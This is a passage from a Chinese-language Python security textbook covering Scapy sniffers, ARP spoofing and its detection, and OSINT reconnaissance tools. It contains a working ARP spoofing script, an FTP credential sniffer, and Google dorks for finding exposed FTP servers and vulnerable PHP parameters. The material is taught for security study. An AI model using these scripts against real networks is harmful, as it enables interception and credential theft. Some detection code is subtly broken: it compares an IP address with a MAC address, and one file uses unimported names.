    a = sniff(filter="udp and port 53", prn=count_dns_request, count=500)
except KeyboardInterrupt:
    pass
print("[*] 嗅探器已停止。正在显示结果")
print("DNS查询数量:", number_dns_queries)
print("[+] 域名:")
for domain in dns_domains:
    print(domain.decode())
if __name__ == '__main__':
    main()

要执行前面的代码，读者必须使用组合键 *Ctrl+C* 停止它，才能在控制台看到打印出的DNS查询。

```
$ sudo python scapy_dns_sniffer.py
[*] 正在执行DNS嗅探器...
[*] 使用 Ctrl+C 停止程序并查看结果...
^C [*] 嗅探器已停止。正在显示结果
DNS查询数量: 186
[+] 域名:
signaler-pa.clients6.google.com.
Api.swapcard.com.
ukc-word-edit.officeapps.live.com.
Browser.events.data.microsoft.com.
Incoming.telemetry.mozilla.org.
contile-images.services.mozilla.com.
Docs.google.com.
...........
```

## 使用scapy进行网络取证

Scapy对于执行网络取证，例如分析SQL注入攻击或从服务器提取FTP凭证也很有用。借助Python scapy模块，我们可以分析网络数据包，以识别攻击者何时/何地/如何执行此类攻击。

例如，我们可以开发一个简单的脚本，在登录FTP服务器时检测FTP用户凭证。你可以在scapy文件夹中的scapy_ftp_sniffer.py文件中找到以下代码：

```
import re
import argparse
from scapy.all import sniff, conf
from scapy.layers.inet import IP
def ftp_sniff(packet):
    dest = packet.getlayer(IP).dst
    raw = packet.sprintf('%Raw.load%')
    print(raw)
    user = re.findall(f'(?i)USER (.*)', raw)
    password = re.findall(f'(?i)PASS (.*)', raw)
    if user:
        print(f'[*] 检测到FTP登录到 {str(dest)}')
        print(f'[+] 用户账户: {str(user[0])}')
    if password:
        print(f'[+] 密码: {str(password[0])}')
```

为了提取到FTP服务器的连接凭证，我们创建了一个辅助函数来检查数据包是否在指定的传输层包含端口。如果它是与端口21关联的数据包并使用TCP，我们就会检查与用户和密码相关的明文数据。

在我们的主程序中，我们配置了执行脚本所需的参数，并使用sniff()函数过滤对应于FTP服务的端口21上的TCP数据包：

```
if __name__ == '__main__':
    parser = argparse.ArgumentParser(usage='python3 ftp_sniff.py <interface>')
    parser.add_argument('interface', type=str, metavar='INTERFACE',
                        help='指定要监听的接口')
    args = parser.parse_args()
    try:
        sniff(iface=args.interface, filter='tcp port 21', prn=ftp_sniff)
    except KeyboardInterrupt:
        exit(0)
```

要测试前面的脚本，我们可以在选定的接口上捕获数据包，同时连接到FTP服务器：

```
$ sudo python scapy_ftp_sniffer.py wlo1
'USER anonymous\r\n'
[*] 检测到FTP登录到 64.50.236.52
[+] 用户账户: anonymous\r\n'
??
'331 Please specify the password.\r\n'
??
'PASS \r\n'
[+] 密码: \r\n'
'230 Login successful.\r\n'
$ ftp ftp.us.debian.org
ftp: Trying 64.50.236.52 ...
Connected to ftp.us.debian.org.
Name (ftp.us.debian.org:linux): anonymous
331 Please specify the password.
Password:
230 Login successful.
Remote system type is UNIX.
Using binary mode to transfer files.
```

## 使用scapy检测ARP欺骗攻击

ARP欺骗，也称为ARP投毒，是一种攻击类型，其中恶意用户在**局域网**上发送伪造的**ARP**消息。这导致攻击者的MAC地址与网络上合法计算机或服务器的IP地址相匹配。

这种攻击允许我们毒害受害者的ARP缓存表，并执行诸如**中间人攻击**、**拒绝服务攻击**或会话劫持等技术。

这种攻击包括发送虚假的ARP消息，其目的是将攻击者的MAC地址与另一个节点（如默认网关）的IP地址关联起来。目的是向受害者的计算机（由IP和MAC地址引用）发送一个数据包，将网关IP与我们的MAC地址（攻击计算机）关联起来。结果，受害计算机的ARP表被修改为攻击计算机的MAC地址。

在此攻击中涉及的主要元素包括：

- 源IP地址 (psrc)
- 目标IP地址 (pdst)
- 源MAC地址 (hwsrc)
- 目标MAC地址 (hwdst)

在下面的脚本中，我们实现了ARP欺骗，其中我们请求目标和网关的IP地址。从这些IP地址中，我们获取源和目标MAC地址。最后，我们实现了arp_spoofing()方法来发送ARP请求。你可以在scapy文件夹中的scapy_arp_spoofing.py文件中找到以下代码：

```
from scapy.all import *
def get_mac_address(ip_address):
    broadcast = Ether(dst="ff:ff:ff:ff:ff:ff")
    arp_request = ARP(pdst=ip_address)
    arp_request_broadcast = broadcast / arp_request
    answered_list = srp(arp_request_broadcast, timeout=1, verbose=False)
    return answered_list[0][0][1].hwsrc
def arp_spoofing(target_ip, gateway_ip, target_mac, gateway_mac):
    packet = ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=gateway_ip)
    send(packet, count=2, verbose=False)
    packet = ARP(op=2, pdst=gateway_ip, hwdst=gateway_mac, psrc=target_ip)
    send(packet, count=2, verbose=False)
if __name__ == '__main__':
    target_ip = input("输入目标IP:")
    gateway_ip = input("输入网关IP:")
    target_mac = get_mac_address(target_ip)
    gateway_mac = get_mac_address(gateway_ip)
    arp_spoofing(target_ip, gateway_ip, target_mac, gateway_mac)
```

我们将继续介绍如何使用scapy检测此类攻击。

## 使用Scapy检测虚假ARP攻击

我们的脚本将能够检测某些数据包是否具有伪造的ARP层。sniff()函数将接受一个回调函数，应用于每个被嗅探的数据包。通过参数store = False，我们告诉sniff()函数丢弃嗅探到的数据包，而不是将它们存储在内存中，这在脚本长时间运行时很有用。

我们可以使用以下命令检查要嗅探的机器的接口：

```
>>> conf.iface
<NetworkInterface wlo1 [UP+BROADCAST+RUNNING+SLAVE]>
```

要确定是否存在ARP欺骗，需要将响应的MAC与原始MAC进行比较。如果它们不相等，则意味着正在发生ARP欺骗攻击：

```
>>> for packet in packets:
>>>     if packet[ARP].op == 2:
>>>         real_mac = packet[ARP].psrc
>>>         response_mac = packet[ARP].hwsrc
>>>         if real_mac != response_mac:
>>>             print("[+]检测到ARP欺骗: ", packet[ARP].psrc, packet[ARP].pdst)
```

我们可以开始创建一个函数，该函数给定一个IP地址，获取其MAC地址。为此，我们可以使用ARP函数发出ARP请求，并获取给定IP地址的MAC地址。在此函数中，我们使用Ether函数将广播MAC地址设置为"ff:ff:ff:ff:ff:ff"。要获取MAC地址，我们可以使用srp()方法并访问此函数返回的结果中的hwsrc字段。你可以在scapy文件夹中的scapy_arp_sniffer.py文件中找到以下代码。

```
import scapy.all as scapy
def sniff(interface):
    scapy.sniff(iface=interface, store=False, prn=process_sniffed_packet)
def get_mac_address(ip_address):
    broadcast = Ether(dst="ff:ff:ff:ff:ff:ff")
    arp_request = ARP(pdst=ip_address)
    arp_request_broadcast = broadcast / arp_request
    answered_list = srp(arp_request_broadcast, timeout=1, verbose=False)
    return answered_list[0][0][1].hwsrc
def process_sniffed_packet(packet):
    if packet.haslayer(scapy.ARP) and packet[scapy.ARP].op == 2:
        originalmac = get_mac_address(packet[scapy.ARP].psrc)
        responsemac = packet[scapy.ARP].hwsrc
        if originalmac != responsemac:
            print("[*] 警告!!! 你正在遭受攻击，ARP表正在被投毒。!")
```

if __name__ == '__main__':
    sniff("wlo1")

在前面的代码中，我们定义了一个 `process_sniffed_packet()` 方法来处理捕获的数据包。该方法能够检查数据包是否为 ARP 数据包，或者是否为 ARP 响应。在检查我们的网络是否遭受此类攻击时，目标是比较原始 MAC 地址与响应中的 MAC 地址。如果它们不同，则意味着由于 ARP 表的更改而发生了 ARP 欺骗。

应用于计算机安全领域，这些工具使我们能够执行扫描和/或网络攻击。scapy 的主要优势在于，它提供了在底层修改网络数据包的能力，使我们能够使用现有的网络协议，并根据我们的需求对其进行参数化。

## 总结

在本章中，我们通过一些 Python 模块，如 **pcapy-ng** 和 **scapy**，了解了数据包构造和嗅探的基础知识。在我们的安全评估中，我们可能需要原始输出和对数据包拓扑基本级别的访问，以便我们可以分析信息并自行做出决策。scapy 最吸引人的部分在于，它可以被导入并用于创建网络工具，而我们无需从头开始创建数据包。

在下一章中，我们将探索 Python 中的编程包，这些包帮助我们使用 **开源情报 (OSINT)** 工具从服务器提取公共信息。我们还将回顾用于获取与横幅和 DNS 服务器相关信息的工具，以及使用 Python 应用模糊测试过程的其他工具。

## 问题

在结束之际，这里有一系列问题供你测试关于本章材料的知识。你可以在 *附录* 的 *评估* 部分找到答案：

1.  哪个 scapy 函数可以像 tcpdump 或 Wireshark 等工具一样捕获数据包？
2.  必须使用 scapy 调用哪个方法来检查特定机器（主机）上的特定端口（端口）是打开还是关闭，并显示有关数据包如何发送的详细信息？
3.  在 scapy 中实现 traceroute 命令需要哪些函数？
4.  在 scapy 中发送数据包的方法有哪些？
5.  `sniff()` 函数的哪个参数允许我们定义一个将应用于每个捕获数据包的函数？

## 延伸阅读

在以下链接中，你可以找到有关所提及工具的更多信息以及一些已注释模块的官方 Python 文档：

-   Scapy 文档：https://scapy.readthedocs.io/en/latest/
-   使用 scapy 开发的工具：https://github.com/secdev/awesome-scapy#tools
-   scapy 入门：https://scapy.readthedocs.io/en/latest/usage.html
-   使用 Python 开发的有用网络流量嗅探器：
    https://github.com/Roshan-Poudel/Python-Scapy-Packet-Sniffer
    https://github.com/EONRaider/Packet-Sniffer

## 加入我们的 Discord 社区

加入我们社区的 Discord 空间，与作者和其他读者进行讨论：

https://packt.link/SecNet

![](img/94718076aff7986b25e38f5571b77c9e_228_0.png)

# 第 3 部分

## 使用 Python 进行服务器脚本编写和端口扫描

在本部分中，你将学习如何使用 Python 库进行服务器脚本编写，以使用 OSINT 工具从服务器收集信息，并连接到许多不同类型的服务器以使用特定工具（如端口扫描）检测漏洞。

本书的这一部分包含以下章节：

-   第 6 章，使用 OSINT 工具从服务器收集信息
-   第 7 章，与 FTP、SFTP 和 SSH 服务器交互
-   第 8 章，使用 Nmap 扫描器

# 6

## 使用 OSINT 工具从服务器收集信息

本章将向你介绍允许使用 **开源情报 (OSINT)** 工具从公开暴露的服务器中提取信息的模块。收集到的信息，例如域名、主机名或 Web 服务，在执行渗透测试或审计过程中将非常有用。

我们将回顾诸如 Google Dorks、SpiderFoot、dnspython、DNSRecon 以及其他用于使用 Python 应用模糊测试过程的工具。OSINT 侦察和应用模糊测试具有不同的目的。OSINT 通常是一种被动练习，旨在收集信息，然后可以利用这些信息进行攻击，而模糊测试则由自动注入攻击组成。在这一点上，我们可以使用 OSINT 技术来帮助集中模糊测试/自动攻击。

本章将涵盖以下主题：

-   OSINT 的基础知识
-   使用 Google Dorks 查询获取有关目标域的信息
-   使用 SpiderFoot 从服务器和域获取信息
-   使用 dnspython 和 DNSRecon 工具获取有关 DNS 服务器的信息
-   使用模糊测试获取服务器上的易受攻击地址

## 技术要求

为了充分利用本章内容，你需要在本地计算机上安装 Python 发行版，并具备一些关于 HTTP 协议的基础知识。我们将使用 Python 3.10 版本，可从 https://www.python.org/downloads 获取。

本章的示例和源代码可在 GitHub 仓库 https://github.com/PacktPublishing/Python-for-Security-and-Networking 中找到。

本章解释的一些工具需要安装以下程序：Docker：https://www.docker.com。

查看以下视频以查看实际代码：https://packt.link/Chapter06。

## 介绍开源情报 (OSINT)

OSINT 是收集和分析公开可访问的信息以产生可操作情报的过程。OSINT 用于许多领域，例如金融、技术、警察、军事和营销。例如，OSINT 技术允许在执法部门内部进行调查，以识别潜在的恐怖主义威胁或跟踪和追踪个人。

如果我们专注于网络安全，我们会发现 OSINT 有多种应用：

-   **它在渗透测试的侦察阶段使用**，旨在发现组织中的主机。示例：Whois 信息、子域发现、DNS 信息、查找配置文件、查找密码。
-   **这些类型的技术通常用于社会工程**攻击，旨在获取有关特定用户在社交网络上的所有信息。从防御的角度来看，意识到恶意行为者可以公开获取的信息，将有可能避免“落入”网络钓鱼攻击。
-   **它用于预防网络攻击**，获取使我们警惕组织可能遭受的威胁的信息。例如，公司可以使用 OSINT 技术来检测其组织在基础设施层面或社交网络暴露中可能存在的漏洞或薄弱点，以检测攻击者可能使用的信息。

OSINT 学科有一个过程，允许将从各种公共和可访问来源获得的数据转化为信息，将其转化为可用于做出决策的情报。大多数组织为获取有关特定目标的信息而遵循的过程在该领域被称为情报周期，由以下阶段组成：

-   **需求：** 这是确定决策者必须满足和提出的所有需求的阶段。
-   **信息来源：** 必须记住，互联网上可用的信息量几乎是无限的，因此我们必须识别和指定最相关的来源以优化获取过程。
-   **获取过程：** 这是我们获取信息的阶段。
-   **处理和分析：** 这包括格式化我们找到的所有内容，过滤、分类并建立所获取数据的优先级级别。
-   **情报：** 这包括以有效、有用和可理解的方式呈现所获得的信息，以便能够正确利用，回答所有初始问题并允许决策者做出决策。

工具的使用将促进调查工作。每个工具都深入到一个特定领域，它们的结合将使我们能够为调查获取大量信息。我们现在将更详细地讨论这些工具。

## Google Dorks 和 Google Hacking 数据库

Google Dorks 或 Dorking，也称为 Google Hacking，是一种技术，它通过应用 Google 的高级搜索，使用称为 Dorks 的运算符（指定条件的符号）过滤结果，从而在互联网上查找特定信息。

例如，如果你想了解你的登录凭据是否在你使用的任何在线服务上暴露，你可以使用运算符 `inurl` 和 `intext`，如下所示：**inurl: [网站的 URL] AND intext: [密码]**。

Google 会自动索引任何网站的内容，这使我们能够通过这种方式获取各类信息。在 Google Hacking 数据库（https://www.exploit-db.com/google-hacking-database）中，我们可以找到大量不同的 Dork，其他黑客利用这些 Dork 执行各种高级搜索。

## Google Hacking 数据库

![](img/94718076aff7986b25e38f5571b77c9e_234_0.png)

Google Hacking 数据库是 exploit-db.com 网站上提供的一项服务，它包含一组基于 Google dork 的搜索模式，用于查找信息。在该网站上，可以选择不同的类别，例如易受攻击的服务器、敏感信息泄露、易受攻击的文件、特定错误消息等。

## Maltego

Maltego (https://www.maltego.com) 是一款强大的工具，它收集关于目标的信息，并以图形形式向我们展示，从而允许我们分析节点及其组成部分之间建立的不同关系。在识别阶段，当我们针对一家公司、个人或网站时，这是一个有趣的工具，因为它将返回大量交叉引用的信息，并帮助我们对可以继续调查的向量进行多次枚举。

该工具可以从域名、IP 地址和电子邮件等元素中收集开源信息。Maltego 基于转换的概念工作，转换相当于执行搜索以获取关于给定实体的信息。可以对这些元素中的每一个执行转换，这些是允许分析并基于特定类型数据收集尽可能多信息的例程。在下面的截图中，我们可以看到通过 **python.org** 域名获取的 DNS 服务器和 NS 服务器。

![](img/94718076aff7986b25e38f5571b77c9e_235_0.png)

一旦我们获得了 **python.org** 域名的 DNS 服务器，我们就可以使用该实体上的转换来执行特定搜索。例如，我们可以搜索电子邮件地址或执行反向查找。

在下面的截图中，我们可以看到可以应用于 mail.python.org 实体的转换。

![](img/94718076aff7986b25e38f5571b77c9e_236_0.png)

图 6.3：在 DNS 服务器上运行转换

## Photon

Photon (https://github.com/s0md3v/Photon) 作为一个爬虫工作，它使用网页抓取技术执行从网页搜索和提取信息的整个过程。在下面的执行中，我们使用 scanme.nmap.org 域名，通过网络爬虫提取 URL。

```
$ python3.10 photon.py -u scanme.nmap.org -l 3 -t 100 --wayback

    __  __       _         __     __
   / / / /___  (_)___    / /____/ /_
  / /_/ / __ \/ / __ \  / __/ __  __/
 / __  / /_/ / / / / / / /_/ / / / /
/_/ /_/\____/_/_/ /_/  \__/\__,_/_/ v1.3.2
```

```
[~] Fetching URLs from archive.org
[+] Retrieved -1 URLs from archive.org
[~] Level 1: 1 URLs
[!] Progress: 1/1
[~] Level 2: 1 URLs
[!] Progress: 1/1
[~] Crawling 1 JavaScript files
[!] Progress: 1/1
----------------------------------------
[+] Internal: 3
[+] Scripts: 1
[+] External: 37
----------------------------------------
[!] Total requests made: 4
[!] Total time taken: 0 minutes 2 seconds
[!] Requests per second: 1
[+] Results saved in scanme.nmap.org directory
```

## The Harvester

The Harvester (https://github.com/laramies/theHarvester) 是一个有趣的命令行工具，用 Python 开发，用于收集网络上的公开信息（电子邮件、子域名、名称、URL）。这种信息收集可以通过两种方式完成：被动和主动。通过被动扫描，我们不会在任何时候与目标交互，而是通过集成到工具中的不同搜索引擎获取所有信息。另一方面，主动扫描使用暴力技术与目标交互。

## Censys

Censys 是一个强大的搜索引擎，用于搜索连接到互联网的设备。它与 Shodan 有相似之处，但可以作为调查的补充工具，因为它在操作上呈现不同的细微差别，这将使我们能够获得不同的结果。

我们可以使用此服务来搜索主机、域名和 IP 地址。

![](img/94718076aff7986b25e38f5571b77c9e_238_0.png)

## crt.sh

crt.sh 允许我们基于证书透明度日志查找子域名。crt.sh 让你搜索 CA 或域名使用的 SSL/TLS 证书。通过以下请求，我们可以获取 python.org 域名的子域名（https://crt.sh/?q=python.org）。

![](img/94718076aff7986b25e38f5571b77c9e_238_1.png)

## DnsDumpster

DnsDumpster (https://dnsdumpster.com) 是一个有趣的工具，它通过其搜索引擎为我们提供大量关于域名的信息。所有信息都是通过查询不同的搜索引擎收集的，无需对目标域名进行暴力破解。数据是通过查询 Alexa top 100 万搜索引擎（Google、Bing 等）、Common Crawl、Certificate Transparency、Max Mind、Team Cymru、Shodan 和 scans.io 等平台获得的。

在下面的截图中，我们可以看到 python.org 域名的 DNS 服务器和 MX 记录。

![](img/94718076aff7986b25e38f5571b77c9e_239_0.png)

## WaybackMachine

互联网“时间机器”（https://archive.org）是一个资源，允许我们查看过去不同时间的网页。该项目自 1996 年以来一直在存档不同版本的网页，拥有 5440 亿个网页。WaybackMachine 允许我们查看不同日期的复制网站，这给了我们机会查阅已被删除或隐藏的信息。

在下面的截图中，我们可以看到 python.org 域名在 2000 年至 2023 年间的网页存档。

![](img/94718076aff7986b25e38f5571b77c9e_240_0.png)

## OSINT 框架

OSINT 框架 (https://osintframework.com) 是一个编译了许多 OSINT 工具的项目。在 OSINT 框架网站上，我们可以找到按不同类别排序的不同工具的链接。

其中许多是 Web 工具，其他则链接到 GitHub 仓库，我们可以从中安装工具。

![](img/94718076aff7986b25e38f5571b77c9e_241_0.png)

图 6.8：OSINT 框架

## Blackbird

BlackBird (https://github.com/p1ngul1n0/blackbird) 是一个 OSINT 工具，允许我们通过用户名快速搜索不同社交网络上的账户。每次执行用户名搜索时，该工具都能够从仓库中包含的 1000 个用户代理列表中随机选择一个（https://github.com/p1ngul1n0/blackbird/blob/main/useragents.txt）。

从该列表中随机选择用户代理的目的是防止请求被阻止。第一步是安装 requirements.txt 文件中的依赖项：

```
$ vi requirements.txt
aiohttp==3.8.1
beautifulsoup4==4.11.1
colorama==0.4.4
Flask==2.1.1
Flask_Cors==3.0.10
requests==2.28.1
gunicorn
$ pip install -r requirements.txt
```

该工具的基本用法是按用户名搜索：

```
$ python blackbird.py -u <username>
```

我们还可以选择使用以下命令获取工具支持的站点列表：

```
$ python blackbird.py --list-sites
```

我们还可以运行一个用 Flask 开发的 Web 服务器，从浏览器访问 http://127.0.0.1:5000 地址：

```
$ python blackbird.py --web
```

## Shodan 搜索引擎

与其他搜索引擎不同，Shodan 不搜索网页内容，而是索引来自 HTTP 请求头的公开暴露服务器的信息，例如操作系统、横幅、服务器类型和版本。

Shodan 的搜索提供了使用高级搜索运算符（也称为 dork）和从 Web 界面使用高级过滤器来快速搜索特定目标的能力。Shodan 提供了一组特殊的过滤器，允许我们优化搜索结果。在这些过滤器中，我们可以重点介绍以下内容：

- **after/before**：按日期过滤结果
- **country**：过滤结果，查找特定国家/地区的设备
- **city**：过滤结果，查找特定城市的设备

## BinaryEdge 搜索引擎

**BinaryEdge** 是一项服务，其数据库包含与该服务实时动态分析的域名相关的信息。可通过以下链接访问该服务：https://app.binaryedge.io。

与 Shodan 等其他服务相比，该服务的优势之一在于它提供了特定的实用工具，例如枚举子域名和从分布式传感器网络（蜜罐）获取信息，这些传感器会收集它们接收到的每个连接的数据。

要使用此服务，必须注册以使用搜索引擎，并应用一系列过滤器，类似于我们在 Shodan 中的操作方式。免费版本包含最多 250 次请求和 API 访问权限，对于适度使用来说可能绰绰有余。

使用 Python **pybinaryedge** 模块 (https://pypi.org/project/pybinaryedge/)，我们可以像使用 Web 界面一样执行搜索。你可以使用以下命令安装它：

```
$ sudo pip3 install pybinaryedge
```

该库还实现了一个 CLI binaryedge 工具：

```
usage: binaryedge [-h] {config,ip,search,dataleaks} ...

Request BinaryEdge API

positional arguments:
  {config,ip,search,dataleaks}
                        Commands
  config         Configure pybinary edge
  ip             Query an IP address
  search         Search in the database
  dataleaks       Search in the leaks database
  domains        Search information on a domain

optional arguments:
-h, --help     show this help message and exit
```

为了执行搜索，我们首先需要在配置级别设置注册服务时获得的密钥。

```
$ binaryedge config --key
usage: binaryedge config [-h] [--key KEY]
binaryedge config: error: argument --key/-k: expected one argument
```

现在你已经了解了如何使用 OSINT 工具获取服务器信息的基础知识，让我们继续学习如何使用 Google Dorks 获取信息。

## 使用 Google Dorks 获取信息

Google Dorking 是一种技术，它通过应用 Google 的高级搜索，使用称为 dorks 的运算符过滤结果，从而在互联网上查找特定信息。

这种 **OSINT** 技术通常被记者、研究人员以及当然在网络安全领域使用。在网络安全领域内，它对于侦察阶段来说是一项非常有趣的技术，因为借助它，将能够列出不同的资产、搜索易受攻击的版本、查找感兴趣的数据，甚至查找目标的信息泄露。

需要注意的是，Dorking 并非 Google 独有。其他搜索引擎如 Bing 和 DuckDuckGo 也使用此技术。由于每个搜索引擎索引信息的方法不同，它们返回的结果（在等效的 dorks 下）可能会有所不同，这将增加调查的丰富性。

必须考虑到 Google 拥有非常强大的爬虫系统，它索引了互联网上的所有内容，包括敏感信息。这样，通过 Google Dorking，我们将能够获取对调查极具价值的信息，包括有关人员/组织的信息、密码、机密文档、易受攻击服务的版本以及暴露的目录。

## Google Dorks

为了成功应用 Google Dorking，需要理解最常用的运算符。运算符是用于以不同方式过滤索引信息的命令，从而实现所谓的高级搜索。

最常用的运算符及其用途如下所示。同样值得注意的是，运算符的使用可以组合以使搜索更加精确。

- **site:** 搜索指定的网站
- **filetype:** 搜索具有指定文件扩展名的结果
- **inurl:** 在 URL 中搜索指定的单词
- **intext:** 结果出现在内容中包含指定单词的页面
- **intitle:** 结果出现在标题中包含指定单词的页面
- **allinurl:** 在 URL 中搜索所有指定的单词
- **allintext:** 结果出现在内容中包含所有指定单词的页面
- **allintitle:** 结果出现在标题中包含所有指定单词的页面
- **cache:** 将显示所分析域名的缓存版本

在以下仓库中，我们找到了一个 dorks 列表，可用于在主要搜索引擎中执行搜索：https://github.com/cipher387/Dorks-collections-list。

我们可以使用以下运算符进一步细化搜索：

- 要搜索 PDF 文件，我们可以使用以下 dork：`filetype:pdf`
- 要搜索 PHP 脚本页面中可能存在的漏洞参数，我们可以使用 `inurl:php?=id1`
- 要查找暴露的 FTP 服务器，我们可以使用 `intitle:"index of" inurl:ftp`

要查找更多 Dorks 示例，**GHDB (Google Hacking Database)** https://www.exploit-db.com/google-hacking-database 是一个开源项目，收集了许多已知的 dorks，这些 dorks 可以揭示互联网上公开可用的有趣且可能是机密的信息。该项目由网络安全领域的知名组织 Offensive Security 维护。在此项目中，你将能够看到相当高级的 dorks，它们被分为不同的类别，在进行调查时非常有用。

## Katana：一个用于 Google Hacking 的 Python 工具

Katana (https://github.com/TebbaaX/Katana) 是一个简单的 Python 工具，可自动化 Google Hacking/Dorking 过程。你可以使用以下命令通过 Python 包管理器安装依赖项：

```
$ python3 -m pip install -r requirements.txt
```

安装依赖项后，我们可以使用 -h 选项执行它以查看其提供的不同选项。在这种情况下，它根据我们的需求提供 4 个基本操作选项：

```
$ python kds.py -h
usage: katana-ds.py [-h] [-g] [-s] [-t] [-p]

optional arguments:
  -h, --help     show this help message and exit
  -g, --google   google mode
  -s, --scada    scada mode
  -t, --tor      Tor mode
  -p, --proxy    Proxy mode
```

Google 模式为你提供 1 个输入来配置 "Dork"。你可以依赖 Google Hacking Database 来了解应放置哪个命令。Scada 模式在 Google 上搜索在线的 PLC，发出多个请求可能导致我们的 IP 被 Google 封禁。因此，我们可能需要尝试不同的顶级域名 (TLDs)。代理模式扫描代理服务器并显示它们。每次将打印 100 个不同的代理服务器。

## Dorks hunter

Dorks hunter (https://github.com/six2dez/dorks_hunter) 是一个搜索有用 Google dorks 的实用程序。你可以使用以下命令安装和执行它：

```
$ git clone https://github.com/six2dez/dorks_hunter
$ cd dorks_hunter
$ pip3 install -r requirements.txt
$ python dorks_hunter.py -h
usage: dorks_hunter.py [-h] --domain DOMAIN [--results RESULTS] [--output OUTPUT]

Simple Google dork search

optional arguments:
  -h, --help                show this help message and exit
  --domain DOMAIN, -d DOMAIN
                            Domain to scan
  --results RESULTS, -r RESULTS
                            Number of results per search, default 10
  --output OUTPUT, -o OUTPUT
                            Output file
```

其基本操作包括使用 -d 参数指定我们要执行搜索的域名：

```
$ python dorks_hunter.py -d python.org
# .git folders (https://www.google.com/search?q=inurl%3A%5C%22%2F.git%5C%22%20python.org%20-github)
https://mail.python.org/pipermail/python-dev/2018-September/155058.html
https://mail.python.org/pipermail/python-checkins/2012-June/114493.html
https://mail.python.org/pipermail/python-bugs-list/2016-March/295552.html
https://www.python.org/search/?q=if%20then%20else%20syntax&page=5
https://www.programcreek.com/python/example/63471/git.__version__
https://www.mail-archive.com/search?l=python-dev@python.org&q=subject:%22Re%3A%5C%5BPython%5C+Dev%5C%5D+make+patchcheck+and+git+path%22&o=newest&f=1
https://stackoverflow.com/questions/5837948/how-to-skip-hg-git-svn-directories-while-recursing-tree-in-python
https://stackoverflow.com/questions/58280196/how-can-i-include-python-module-from-an-outer-folder-in-the-docker-image
https://stackoverflow.com/questions/25229592/python-how-to-implement-something-like-gitignore-behavior
https://stackoverflow.com/questions/48046688/tried-to-install-a-python-package-but-encountered-cannot-find-lgcc-s-error
....
```

在本节中，我们分析了许多工具，这些工具使我们能够获取有关服务器和域名的信息。这些信息在渗透测试过程中可能很有用，可用于获取可能的漏洞，如泄露和暴露的信息。

现在你已经了解了如何使用 Google Dorks 工具获取服务器信息的基础知识，让我们继续学习如何从特定域名获取有关名称服务器、邮件服务器和 IPv4/IPv6 地址的信息。

## 使用 SpiderFoot 获取信息

SpiderFoot https://www.spiderfoot.net 是一款侦察工具，它通过查询超过 100 个公共数据源来收集域名、姓名、电子邮件、地址等信息。与我们讨论过的许多工具一样，它高度自动化，使我们能够轻松收集大量信息。

该项目 (https://github.com/smicallef/spiderfoot) 使用 Python 开发，虽然它可以作为命令行工具使用，但最便捷的工作方式是设置一个 Web 服务器来进行调查过程。可以使用以下指令安装此工具：

```
$ git clone https://github.com/smicallef/spiderfoot.git
$ cd spiderfoot
$ pip3 install -r requirements.txt
$ python3 sf.py -l 127.0.0.1:5001
```

运行服务器的另一种方式是使用 Docker 镜像。在仓库中，我们可以看到一个 Dockerfile，其中包含如何使用以下命令在 Docker 中创建镜像的清单和声明：

```
$ sudo docker build . Spiderfoot
```

镜像创建过程完成后，我们就可以通过以下方式执行容器来使用它：

```
$ sudo docker run -p 5001:5001 spiderfoot
```

服务器启动后，只需打开 Web 浏览器并访问指定的端口，如以下图像所示，主菜单包含 3 个部分：**新建扫描**、**扫描**和**设置**。

在**设置**部分，配置与第三方平台的集成，其中包括 Shodan、Hunter.io、Haveibeenpwned、ipinfo.io、phishtank 和 Robtex 等工具，以及许多其他工具。

SpiderFoot 与互联网上可用的服务有超过 200 个集成。其中一些需要 API 密钥，但它也有其他完全开放的服务，无需账户即可使用。

> 由于有许多服务可以集成到 SpiderFoot 实例中，因此可以导入和导出 API 密钥。因此，例如，如果您有一个安装了多个已配置服务和已建立 API 的工具，您可以导出该配置并将其导入到另一个 SpiderFoot 安装中，这样您就不必浪费时间重新配置这些集成了。

一旦应用了与待分析目标相关的配置，下一步就是从**新建扫描**部分启动扫描。扫描的目标可以是域名、IP 地址、电子邮件或用户名。

此外，可以配置扫描类型，可以按用例、所需数据或模块进行配置。最常见的是检查**按用例**中出现的选项之一，因为它们加载了执行不同类型调查所需的模块：

- **全部**：启用 SpiderFoot 中配置的所有模块和集成。这意味着可以从目标获取更多信息，但同时也意味着过程会更慢，并且可能更具侵入性。
- **足迹**：此类调查加载那些允许使用搜索引擎和爬取过程获取目标信息的模块。这是一种适合获取目标网络环境信息的调查类型。
- **调查**：此类调查旨在确定目标是否为恶意实体，因此它搜索与黑名单、已知恶意软件分发站点等相关的服务。
- **被动**：这是所有调查类型中最轻量级的，旨在减少侵入性，仅加载对我们的目标执行基本信息收集的模块。

一旦选择了目标和要启动的调查类型，您只需启动扫描并等待 SpiderFoot 完成其工作即可。

结果将显示在**扫描**选项卡中，其中显示每个扫描的状态，并且可以访问以检查其能够提取的详细信息。

## SpiderFoot 模块

SpiderFoot 作为开源情报工具运行，与不同的可用数据源集成，并使用多种数据分析方法，使数据导航变得容易。该工具具有多个模块，对应于您将要审查的服务。

SpiderFoot 可以在审计的侦察和探索阶段帮助我们，特别是在研究足迹时。它在任何我们想要执行数据挖掘或查找目标公共信息的上下文中也很有用。所述目标可以是 IP 地址、域名、子域或子网。

## 使用 DNSPython 和 DNSRecon 获取 DNS 服务器信息

在本节中，我们将在 Python 中创建一个 DNS 客户端，并了解该客户端如何获取有关名称服务器、邮件服务器和 IPv4/IPv6 地址的信息。

## DNS 协议

DNS 代表**域名服务器**，是用于将 IP 地址与域名关联的域名服务。DNS 是一个全球分布的主机名和 IP 地址之间的映射数据库。它是一个开放的分层系统，许多组织选择运行自己的 DNS 服务器。这些服务器允许其他机器解析源自内部网络本身的请求以解析域名。DNS 协议用于不同的目的。最常见的如下：

- **名称解析**：给定主机的完整名称，可以获取其 IP 地址。
- **反向地址解析**：这是前一个的反向机制。给定一个 IP 地址，可以获取与之关联的名称。
- **邮件服务器解析**：给定邮件服务器域名（例如，gmail.com），可以获取用于通信的服务器（例如，gmail-smtp-in.l.google.com）。

DNS 也是设备用来查询 DNS 服务器以将主机名解析为 IP 地址（反之亦然）的协议。**nslookup** 工具随大多数 Linux 和 Windows 系统一起提供，它允许我们在命令行上查询 DNS。使用 nslookup 命令，我们可以发现 python.org 主机具有 IPv4 地址 45.55.99.72：

```
$ nslookup python.org
Non-authoritative answer:
Name:   python.org
Address: 45.55.99.72
```

现在您了解了 DNS 协议，让我们继续学习 DNSPython 模块。

## DNSPython 模块

Python 提供了一个 DNS 模块，用于处理域名到 IP 地址的转换。

